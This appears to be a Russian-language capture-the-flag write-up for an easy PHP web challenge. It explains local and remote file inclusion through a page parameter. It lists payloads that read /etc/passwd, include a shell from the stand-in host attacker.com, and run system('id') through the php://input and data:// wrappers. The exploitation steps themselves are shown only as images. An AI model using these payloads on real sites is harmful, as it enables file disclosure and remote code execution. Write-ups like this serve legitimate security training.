# BotnetV2

Category: web \
Level: Easy

## WRITEUP

### 1. Исследование

Изучаем сервис.

![](img/img_1.png)


Видим что бек написал на PHP, это нам позволяет предположить типичные для php уязвимости:

![](img/img_2.png)


![](img/img_3.png)


### 2. Обнаружение уязвимости

У нас есть параметр page= который возвращает php страницы, предположим, что код выглядить так:

```php
<?php
    if(isset(GET['page'])){
        $page=$_GET['page'];
        include($page.".php");
    }
>
```

В контексте PHP-инъекций функция `include` (а также `require`, `include_once`, `require_once`) имеет следующие основные уязвимости:

**1. Local File Inclusion (LFI)**

Прямая подстановка пользовательского ввода в путь:

Эксплуатация:
```
?page=../../../../etc/passwd
?page=php://filter/convert.base64-encode/resource=/etc/passwd
?page=php://filter/convert.base64-encode/resource=../../../../etc/passwd
```

**2. Remote File Inclusion (RFI)**

При включённой директиве `allow_url_include=On`:

**Эксплуатация:**
```
?lang=http://attacker.com/shell.txt
?lang=//attacker.com/shell.php
```

**3. Wrapper-based attacks**

Техника эксплуатации PHP-инъекций, использующая встроенные потоковые обёртки (например, php://filter, php://input, data://) для чтения исходного кода или выполнения произвольного PHP-кода через функции файлового доступа. Злоумышленник подставляет специальную схему вместо обычного пути к файлу, заставляя интерпретатор обработать данные не как файловую систему, а как поток ввода-вывода с заданными параметрами.

| Обёртка | Назначение | Пример |
|---------|-----------|--------|
| `php://filter` | Чтение исходного кода | `php://filter/convert.base64-encode/resource=index.php` |
| `php://input` | Выполнение POST-данных как кода | POST: `<?php system('id');?>` |
| `data://` | Встраивание произвольного кода | `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpPz4=` |
| `expect://` | Выполнение команд (rare) | `expect://ls` |


### 3. Тестирование

Проверяем LFI с подстановка пользовательского ввода в путь:

![](img/img_4.png)

![](img/img_5.png)


Проверяем RFI с подстановка пользовательского ввода в путь (в случае успеха, это позволяет загрузить удаленный php-шелл с выполнением RCE):

![](img/img_6.png)

Проверяем Wrapper-based attacks:

Пробуем `php://filter`:

![](img/img_7.png)

![](img/img_8.png)

Пробуем `php://input`:

![](img/img_9.png)


### 4. Получаем флаг

Пробуем найти и получить флаг:

![](img/img_10.png)

![](img/img_11.png)

![](img/img_12.png)

Флаг получен.